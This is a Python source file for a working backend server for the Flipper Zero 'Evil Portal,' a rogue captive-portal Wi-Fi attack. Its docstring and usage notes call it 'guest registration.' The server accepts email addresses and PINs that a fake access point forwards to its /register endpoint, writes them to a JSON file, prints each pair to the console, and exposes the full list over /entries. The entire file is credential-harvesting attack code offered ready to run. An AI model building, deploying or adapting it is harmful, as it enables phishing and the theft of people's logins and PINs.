#!/usr/bin/env python3
"""
Real-time registration server for the Flipper Zero Evil Portal.

Receives guest registration data forwarded by the ESP32 (running in AP+STA
mode) and saves each entry to a JSON file on disk. Designed to run on a
laptop on the same network the ESP32 stations to.

Usage:
    python3 server.py                        # defaults: 0.0.0.0:8080, entries.json
    python3 server.py --port 9090            # custom port
    python3 server.py --out registrations.json

The ESP32 Evil Portal config (ap.config.txt) should point its webhook URL
to this server's /register endpoint:
    http://<your-laptop-ip>:8080/register
"""

import argparse
import json
import os
import sys
import threading
from datetime import datetime, timezone
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import parse_qs

DATA_FILE = "entries.json"
DATA_LOCK = threading.Lock()


def load_entries(path):
    if os.path.exists(path):
        with open(path, "r") as f:
            return json.load(f)
    return []


def save_entries(path, entries):
    tmp = path + ".tmp"
    with open(tmp, "w") as f:
        json.dump(entries, f, indent=2)
    os.replace(tmp, path)


class PortalHandler(BaseHTTPRequestHandler):

    def do_GET(self):
        if self.path == "/status":
            entries = load_entries(self.server.data_file)
            body = json.dumps({
                "status": "running",
                "total_entries": len(entries),
            }).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return

        if self.path == "/entries":
            entries = load_entries(self.server.data_file)
            body = json.dumps(entries, indent=2).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return

        self.send_response(404)
        self.end_headers()

    def do_POST(self):
        if self.path != "/register":
            self.send_response(404)
            self.end_headers()
            return

        content_length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(content_length).decode("utf-8", errors="replace")

        params = parse_qs(raw, keep_blank_values=True)
        email = params.get("email", [""])[0].strip()
        pin = params.get("pin", [""])[0].strip()

        if not email and not pin:
            self.send_response(400)
            self.end_headers()
            return

        entry = {
            "email": email,
            "pin": pin,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }

        with DATA_LOCK:
            entries = load_entries(self.server.data_file)
            entries.append(entry)
            save_entries(self.server.data_file, entries)

        count = len(entries)
        print(f"  [{count:>3}] {entry['timestamp']}  {email}  PIN={pin}")

        body = json.dumps({"ok": True}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.end_headers()

    def log_message(self, format, *args):
        pass


def main():
    parser = argparse.ArgumentParser(description="Captive portal registration server")
    parser.add_argument("--host", default="0.0.0.0", help="Bind address (default: 0.0.0.0)")
    parser.add_argument("--port", type=int, default=8080, help="Port (default: 8080)")
    parser.add_argument("--out", default="entries.json", help="JSON output file (default: entries.json)")
    args = parser.parse_args()

    global DATA_FILE
    DATA_FILE = args.out

    server = HTTPServer((args.host, args.port), PortalHandler)
    server.data_file = args.out

    if os.path.exists(args.out):
        existing = load_entries(args.out)
        print(f"  Loaded {len(existing)} existing entries from {args.out}")

    print(f"""
  ┌─────────────────────────────────────────────┐
  │   Captive Portal Registration Server        │
  ├─────────────────────────────────────────────┤
  │   Listening:  http://{args.host}:{args.port}        │
  │   Webhook:    http://<your-ip>:{args.port}/register │
  │   Status:     http://<your-ip>:{args.port}/status   │
  │   Entries:    http://<your-ip>:{args.port}/entries   │
  │   Output:     {args.out:<31}│
  └─────────────────────────────────────────────┘
    """)
    print("  Waiting for registrations...\n")

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print(f"\n  Shutting down. {len(load_entries(args.out))} total entries saved to {args.out}")
        server.server_close()
        sys.exit(0)


if __name__ == "__main__":
    main()
